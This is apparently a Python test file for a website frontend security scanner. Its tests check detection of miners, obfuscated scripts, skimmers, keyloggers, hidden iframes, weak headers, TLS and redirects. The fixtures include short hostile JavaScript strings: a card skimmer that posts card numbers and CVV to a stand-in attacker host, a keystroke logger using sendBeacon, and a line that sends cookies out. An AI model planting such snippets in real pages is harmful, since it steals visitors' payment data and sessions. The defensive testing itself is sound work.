"""v5.6/v5.7 frontend security tests. No live network: fetch/TLS mocked."""
import json

from shellhunt.frontend import (
    FetchResult, analyze_cookies, analyze_headers, analyze_html,
    analyze_js, analyze_redirects, analyze_tls, format_frontend_text,
    scan_url,
)

BASE = "https://shop.example.com/checkout"


def cats(findings):
    return {f.category for f in findings}


def sevs(findings, cat):
    return {f.severity for f in findings if f.category == cat}


# ---- JS deep scan ----

def test_miner_coinhive_critical():
    f = analyze_js("var m=new CoinHive.Anonymous('key'); m.start();", base_url=BASE)
    assert "Critical" in sevs(f, "crypto_miner")


def test_miner_pool_endpoint():
    f = analyze_js("connect('stratum+tcp://pool.evil.example:3333')", base_url=BASE)
    assert "crypto_miner" in cats(f)


def test_wasm_miner_high():
    f = analyze_js("WebAssembly.instantiate(bytes); worker.postMessage({hash:1})", base_url=BASE)
    assert "High" in sevs(f, "crypto_miner")


def test_atob_eval_high():
    f = analyze_js("eval(atob('YWxlcnQoMSk='))", base_url=BASE)
    assert "High" in sevs(f, "js_obfuscation")


def test_packed_code_high():
    f = analyze_js("eval(function(p,a,c,k,e,d){return p}('x',1,1,'y'.split('|')))", base_url=BASE)
    assert "High" in sevs(f, "js_obfuscation")


def test_skimmer_critical():
    js = ("document.querySelectorAll('input').forEach(i=>i.addEventListener('input',()=>{"
          "var card_number=document.getElementById('card_number').value;"
          "fetch('https://collect.evil-cdn.xyz/gate',{method:'POST',body:card_number+cvv})}))")
    f = analyze_js(js, base_url=BASE)
    assert "Critical" in sevs(f, "card_skimmer")


def test_keylogger_exfil_high():
    js = ("document.addEventListener('keydown',e=>{"
          "navigator.sendBeacon('https://log.badhost.top/k',e.key)})")
    f = analyze_js(js, base_url=BASE)
    assert "High" in sevs(f, "data_exfiltration")


def test_cookie_exfil_medium():
    js = "fetch('https://track.other.example/c?'+document.cookie)"
    f = analyze_js(js, base_url=BASE)
    assert "Medium" in sevs(f, "data_exfiltration")


def test_suspicious_redirect_external():
    f = analyze_js("window.location='https://win-prize.xyz/claim'", base_url=BASE)
    assert "High" in sevs(f, "suspicious_redirect")


def test_same_site_redirect_clean():
    f = analyze_js("window.location='https://shop.example.com/thanks'", base_url=BASE)
    assert "suspicious_redirect" not in cats(f)


def test_document_write_script():
    f = analyze_js("document.write('<script src=\"https://x.example/a.js\">')", base_url=BASE)
    assert "js_injection" in cats(f)


def test_benign_js_clean():
    js = ("function add(a,b){return a+b;} "
          "document.getElementById('btn').addEventListener('click',()=>{"
          "fetch('/api/cart',{method:'POST',body:JSON.stringify({id:1})})});")
    f = analyze_js(js, base_url=BASE)
    assert not [x for x in f if x.severity in ("High", "Critical", "Medium")]


def test_benign_minified_no_high():
    js = "var a=function(b){return b*2};for(var i=0;i<100;i++){a(i)}console.log(a(21));" * 5
    f = analyze_js(js, base_url=BASE)
    assert not [x for x in f if x.severity in ("High", "Critical")]


def test_payment_form_same_site_no_skimmer():
    js = ("document.querySelectorAll('input');var card_number=1;"
          "fetch('https://shop.example.com/pay',{method:'POST',body:card_number})")
    f = analyze_js(js, base_url=BASE)
    assert "card_skimmer" not in cats(f)


# ---- headers / cookies / tls / redirects ----

GOOD_HEADERS = {
    "Strict-Transport-Security": "max-age=31536000",
    "Content-Security-Policy": "default-src 'self'; frame-ancestors 'self'",
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    "Permissions-Policy": "camera=()",
}


def test_good_headers_clean():
    assert analyze_headers(GOOD_HEADERS, BASE) == []


def test_missing_headers_flagged():
    f = analyze_headers({}, BASE)
    titles = " ".join(x.title for x in f)
    for label in ("HSTS", "Content-Security-Policy", "X-Content-Type-Options",
                  "Referrer-Policy", "Permissions-Policy", "clickjacking"):
        assert label in titles


def test_http_page_high():
    f = analyze_headers(GOOD_HEADERS, "http://shop.example.com/")
    assert "High" in sevs(f, "no_https")


def test_cookie_flags():
    f = analyze_cookies({"Set-Cookie": "session=abc; Path=/"}, BASE)
    assert f and "HttpOnly" in f[0].title and "Secure" in f[0].title


def test_cookie_good():
    h = {"Set-Cookie": "session=abc; Secure; HttpOnly; SameSite=Lax"}
    assert analyze_cookies(h, BASE) == []


def test_tls_expired_critical():
    f = analyze_tls({"days_left": -3, "issuer": "CN=CA", "protocol": "TLSv1.3"}, BASE)
    assert "Critical" in sevs(f, "tls")


def test_tls_expiring_soon():
    f = analyze_tls({"days_left": 10, "issuer": "CN=CA", "protocol": "TLSv1.2"}, BASE)
    assert "Medium" in sevs(f, "tls")


def test_tls_weak_protocol():
    f = analyze_tls({"days_left": 90, "issuer": "CN=CA", "protocol": "TLSv1.1"}, BASE)
    assert "High" in sevs(f, "tls")


def test_tls_unverifiable():
    assert analyze_tls(None, BASE)


def test_redirect_downgrade_and_external():
    chain = [{"url": "https://shop.example.com/", "status": 302,
              "location": "http://spam.example.top/"}]
    f = analyze_redirects(chain, "http://spam.example.top/")
    assert "High" in sevs(f, "redirect_chain")


def test_redirect_same_site_clean():
    chain = [{"url": "https://shop.example.com/", "status": 301,
              "location": "https://shop.example.com/home"}]
    assert analyze_redirects(chain, "https://shop.example.com/home") == []


# ---- HTML ----

def test_hidden_spam_and_links():
    html = ('<html><body><div style="display:none">cheap viagra casino '
            '<a href="https://spam.example">x</a></div><p>Hello</p></body></html>')
    f, _ = analyze_html(html, BASE)
    assert "High" in sevs(f, "spam_injection")


def test_defacement():
    f, _ = analyze_html("<html><body>Hacked by Someone</body></html>", BASE)
    assert "Critical" in sevs(f, "defacement")


def test_hidden_iframe():
    html = '<iframe src="https://evil.example/x" style="display:none"></iframe>'
    f, _ = analyze_html(html, BASE)
    assert "High" in sevs(f, "hidden_iframe")


def test_mixed_content():
    html = '<script src="http://cdn.example.com/a.js"></script>'
    f, _ = analyze_html(html, BASE)
    assert "mixed_content" in cats(f)


def test_external_script_inventory():
    html = '<script src="https://cdn.jsdelivr.net/npm/lib.js"></script>'
    f, _ = analyze_html(html, BASE)
    assert "Info" in sevs(f, "external_script")


def test_inline_script_deep_scanned():
    html = "<script>eval(atob('eA=='))</script>"
    f, _ = analyze_html(html, BASE)
    assert "js_obfuscation" in cats(f)


def test_clean_page_no_high():
    html = ("<html><head><title>Shop</title></head><body><h1>Welcome</h1>"
            "<script src='/app.js'></script></body></html>")
    f, _ = analyze_html(html, BASE)
    assert not [x for x in f if x.severity in ("High", "Critical", "Medium")]


# ---- full scan_url with mocked fetch/TLS ----

def _fetcher(pages):
    def fetch(url, **kw):
        body, headers, status = pages[url]
        return FetchResult(url, url, status, headers, body, [])
    return fetch


def test_scan_url_full_report():
    pages = {
        "https://shop.example.com": (
            "<html><body>Hi<script src='https://cdn.evil.xyz/m.js'></script></body></html>",
            dict(GOOD_HEADERS), 200),
        "https://cdn.evil.xyz/m.js": (
            "var m=new CoinHive.Anonymous('k');m.start();", {}, 200),
    }
    report = scan_url("shop.example.com", fetcher=_fetcher(pages),
                      tls_checker=lambda u: {"days_left": 90, "issuer": "CN=CA",
                                             "protocol": "TLSv1.3",
                                             "expires": "Jan 1 2027"})
    assert report["status"] == 200
    assert report["summary"]["critical"] >= 1
    assert report["external_scripts_checked"] == ["https://cdn.evil.xyz/m.js"]
    assert any("Blocklist" in x for x in report["limitations"])
    json.dumps(report)  # JSON-ready
    assert "FRONTEND SCAN" in format_frontend_text(report)


def test_scan_url_error_status():
    pages = {"https://gone.example.com/": ("not found", {}, 404)}
    report = scan_url("https://gone.example.com/", fetcher=_fetcher(pages),
                      tls_checker=lambda u: None)
    assert "http_status" in {f["category"] for f in report["findings"]}


def test_scan_url_external_fetch_failure_reported():
    def fetch(url, **kw):
        if "cdn" in url:
            raise OSError("connection refused")
        return FetchResult(url, url, 200, dict(GOOD_HEADERS),
                           "<script src='https://cdn.example.com/a.js'></script>", [])
    report = scan_url("https://shop.example.com/", fetcher=fetch,
                      tls_checker=lambda u: {"days_left": 90, "issuer": "x",
                                             "protocol": "TLSv1.3", "expires": "y"})
    assert any("could not be fetched" in f["title"] for f in report["findings"])


# --- scan-report rule: damage / attacks / defense / benefit on every finding ---
def _assert_guidance(findings):
    assert findings, "expected findings"
    for f in findings:
        assert f.impact and len(f.impact) > 40, f.title
        assert isinstance(f.attacks, list) and len(f.attacks) >= 1, f.title
        assert f.defense and len(f.defense) > 20, f.title
        assert f.benefit and len(f.benefit) > 20, f.title
        d = f.to_dict()
        assert d["impact"] and d["attacks"] and d["defense"] and d["benefit"]

def test_guidance_on_header_findings():
    _assert_guidance(analyze_headers({}, "https://example.com"))
    _assert_guidance(analyze_headers(
        {"Content-Security-Policy": "script-src 'self' 'unsafe-inline'"},
        "https://example.com"))

def test_guidance_on_js_findings():
    _assert_guidance(analyze_js("var m=new CoinHive.Anonymous('k'); m.start();"))
    _assert_guidance(analyze_js(
        "document.querySelectorAll('input'); var c=document.getElementById('card_number');"
        "fetch('https://evil.example/x',{method:'POST',body:c.value});"
        "document.addEventListener('submit',function(){});",
        base_url="https://shop.example/checkout"))

def test_guidance_on_tls_cookie_redirect_html():
    _assert_guidance(analyze_tls({"days_left": -3, "issuer": "X", "protocol": "TLSv1"}, "https://example.com"))
    _assert_guidance(analyze_tls(None, "https://example.com"))
    _assert_guidance(analyze_cookies({"Set-Cookie": "sid=abc"}, "https://example.com"))
    _assert_guidance(analyze_redirects(
        [{"url": "https://example.com", "status": 302}], "http://evil.top/"))
    findings, _ = analyze_html(
        "<html><body>hacked by x<div style='display:none'>viagra casino</div>"
        "<iframe src='https://evil.example' style='display:none'></iframe>"
        "<script src='http://cdn.example/a.js'></script></body></html>",
        "https://example.com")
    _assert_guidance(findings)

def test_guidance_in_scan_report_and_text():
    def fake(url):
        return FetchResult(url=url, final_url=url, status=200, headers={},
                           body="<html><body>hi</body></html>",
                           redirect_chain=[{"url": url, "status": 200}])
    report = scan_url("https://example.com", fetcher=fake,
                      tls_checker=lambda u: {"days_left": 90, "protocol": "TLSv1.3",
                                             "issuer": "X", "expires": "soon"},
                      fetch_external_scripts=False)
    assert report["findings"]
    for f in report["findings"]:
        assert f["impact"] and f["attacks"] and f["defense"] and f["benefit"]
        assert f["why"] and f["fix"]  # backward compat
    text = format_frontend_text(report)
    for label in ("Damage / risk:", "Possible attacks:", "How to defend:",
                  "Benefit of fixing:"):
        assert label in text
